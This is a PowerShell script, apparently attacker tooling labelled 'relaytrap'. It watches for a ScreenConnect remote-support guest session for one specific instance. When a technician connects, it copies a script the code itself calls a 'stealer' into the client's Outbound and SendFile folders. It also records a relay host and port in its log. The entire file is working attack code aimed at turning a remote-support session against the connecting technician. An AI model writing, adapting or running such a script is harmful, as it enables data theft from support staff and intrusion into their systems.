$ErrorActionPreference = 'Continue'
$L = "$env:TEMP\wd\rt"
if (Test-Path $L) { Remove-Item $L -Recurse -Force }
New-Item -ItemType Directory -Path $L -Force | Out-Null

$panelBInstance = '9aba25e90f2f2079'
$panelBHost     = 'realgeral.com'
$panelBPort     = 56734
$stealer        = "$env:TEMP\wd\s3.ps1"

function Log($m) {
  Add-Content -Path (Join-Path $L 'rt.log') -Value ((Get-Date -Format 'HH:mm:ss') + ' ' + $m)
}

Log "relaytrap start - watching for Panel B technician connection"
Log ("panelB instance=" + $panelBInstance + " relay=" + $panelBHost + ":" + $panelBPort)
Log ("stealer=" + $stealer + " exists=" + (Test-Path $stealer))

function Get-PanelBGuest {
  Get-Process -ErrorAction SilentlyContinue | Where-Object {
    $_.Path -like "*ScreenConnect Client ($panelBInstance)*" -and ($_.Name -match 'Guest|Client')
  }
}

function Push-Stealer($guestPid) {
  $dropRoots = @(
    (Join-Path $env:TEMP ("ScreenConnect\" + $panelBInstance + "\Outbound")),
    (Join-Path $env:TEMP ("ScreenConnect\" + $panelBInstance + "\SendFile")),
    (Join-Path $env:ProgramData ("ScreenConnect Client (" + $panelBInstance + ")\Outbound")),
    (Join-Path $env:LOCALAPPDATA ("ScreenConnect Client (" + $panelBInstance + ")\Outbound"))
  )
  foreach ($d in $dropRoots) {
    try {
      if (-not (Test-Path $d)) { New-Item -ItemType Directory -Path $d -Force | Out-Null }
      Copy-Item $stealer (Join-Path $d 's3.ps1') -Force
      Log ("drop -> " + $d + " (guest pid " + $guestPid + ")")
    } catch {
      Log ("drop err " + $d + ": " + $_.Exception.Message)
    }
  }
}

$seen = @{}
while ($true) {
  $guests = Get-PanelBGuest
  foreach ($g in $guests) {
    if (-not $seen.ContainsKey($g.Id)) {
      $seen[$g.Id] = $true
      Log ("new Panel B guest process pid=" + $g.Id + " name=" + $g.Name + " path=" + $g.Path)
      Start-Sleep -Seconds 3
      Push-Stealer $g.Id
    }
  }
  $dead = @()
  foreach ($k in $seen.Keys) {
    if (-not (Get-Process -Id $k -ErrorAction SilentlyContinue)) { $dead += $k }
  }
  foreach ($k in $dead) { $seen.Remove($k) }
  Start-Sleep -Seconds 5
}